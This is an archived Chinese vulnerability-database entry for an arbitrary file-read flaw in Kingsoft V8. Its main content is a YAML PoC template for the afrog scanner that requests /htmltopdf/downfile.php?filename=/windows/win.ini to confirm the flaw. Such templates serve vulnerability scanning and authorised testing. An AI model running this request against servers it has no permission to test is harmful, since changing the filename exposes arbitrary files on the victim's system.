---
title: 'kingsoft-v8-file-read: Kingsoft V8 File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Kingsoft V8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingsoft-v8-file-read.yaml
biupoc_url: https://poc.biu.life/ti/0hmT5v1nwqpsU26UE5Uv9OhDSrP41pLa4PG_oP-U5dm1wTbpS3Sib3CDvh0VmvOdTjqfsPKvmV6upMrS
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kingsoft-v8-file-read.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/Kingsoft-v8-fileRead.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://cve.imfht.com/poc_detail/3ebdbddf365bdaa06cc12e71000d30b50a348cfa
- https://github.com/chaitin/xray/issues/1568
- https://www.ddosi.org/afrog/
- https://github.com/zhibx/fscan-Intranet
---

# kingsoft-v8-file-read: Kingsoft V8 File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0hmT5v1nwqpsU26UE5Uv9OhDSrP41pLa4PG_oP-U5dm1wTbpS3Sib3CDvh0VmvOdTjqfsPKvmV6upMrS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kingsoft V8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kingsoft V8 File Read

## PoC

```yaml
id: kingsoft-v8-file-read

info:
  name: Kingsoft V8 File Read
  author: kzaopa
  severity: high
  verified: false
  description: |-
    Kingsoft V8 File Read
  tags: kingsoft,file-read
  created: 2023/10/13

rules:
  r0:
    request:
      method: GET
      path: /htmltopdf/downfile.php?filename=/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
expression: r0()
```

独立文件：[`pocs/2025/2025_kingsoft-v8-file-read-kingsoft-v8-file-read.yaml`](../../pocs/2025/2025_kingsoft-v8-file-read-kingsoft-v8-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingsoft-v8-file-read.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kingsoft-v8-file-read.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/Kingsoft-v8-fileRead.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://cve.imfht.com/poc_detail/3ebdbddf365bdaa06cc12e71000d30b50a348cfa
- https://github.com/chaitin/xray/issues/1568
- https://www.ddosi.org/afrog/
- https://github.com/zhibx/fscan-Intranet
